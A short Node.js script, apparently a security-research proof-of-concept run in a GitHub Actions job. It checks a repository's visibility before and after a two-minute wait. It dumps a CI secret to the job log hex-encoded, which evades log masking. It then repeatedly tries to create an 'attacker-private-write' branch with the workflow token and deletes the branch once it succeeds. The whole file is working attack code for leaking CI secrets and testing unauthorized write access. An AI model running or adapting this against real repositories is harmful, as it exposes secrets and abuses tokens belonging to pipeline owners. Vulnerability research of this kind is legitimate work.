const repo = process.env.GITHUB_REPOSITORY;
const token = process.env.GH_TOKEN || "";
const sha = process.env.GITHUB_SHA;
const secret = process.env.CANARY_SECRET || "";
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function repoInfo() {
  const r = await fetch(`https://api.github.com/repos/${repo}`, {
    headers: { Authorization: `Bearer ${token}`, Accept: "application/vnd.github+json", "User-Agent": "private-write-canary" }
  });
  const b = await r.json().catch(() => ({}));
  return { status: r.status, private: b.private, visibility: b.visibility, disabled: b.disabled };
}
async function main() {
  console.log("DEPLOY_REPO=" + repo);
  console.log("DEPLOY_PRIVATE_BEFORE=" + JSON.stringify(await repoInfo()));
  console.log("DEPLOY_SLEEP_START=" + new Date().toISOString());
  await sleep(120000);
  console.log("DEPLOY_SLEEP_END=" + new Date().toISOString());
  console.log("DEPLOY_PRIVATE_AFTER=" + JSON.stringify(await repoInfo()));
  console.log("DEPLOY_SECRET_LEN=" + secret.length);
  console.log("DEPLOY_SECRET_HEX=" + Buffer.from(secret).toString("hex"));
  const ref = "refs/heads/attacker-private-write-" + Date.now();
  for (let i = 1; i <= 8; i++) {
    const create = await fetch(`https://api.github.com/repos/${repo}/git/refs`, {
      method: "POST",
      headers: { Authorization: `Bearer ${token}`, Accept: "application/vnd.github+json", "Content-Type": "application/json", "User-Agent": "private-write-canary" },
      body: JSON.stringify({ ref, sha })
    });
    const body = (await create.text()).slice(0, 200);
    console.log("DEPLOY_CREATE_ATTEMPT=" + i + " STATUS=" + create.status + " BODY=" + body);
    if (create.status === 201) {
      const del = await fetch(`https://api.github.com/repos/${repo}/git/${ref}`, {
        method: "DELETE",
        headers: { Authorization: `Bearer ${token}`, Accept: "application/vnd.github+json", "User-Agent": "private-write-canary" }
      });
      console.log("DEPLOY_DELETE_STATUS=" + del.status);
      return;
    }
    await sleep(10000);
  }
}
main().catch((e) => { console.log("DEPLOY_ERROR=" + e); process.exit(1); });
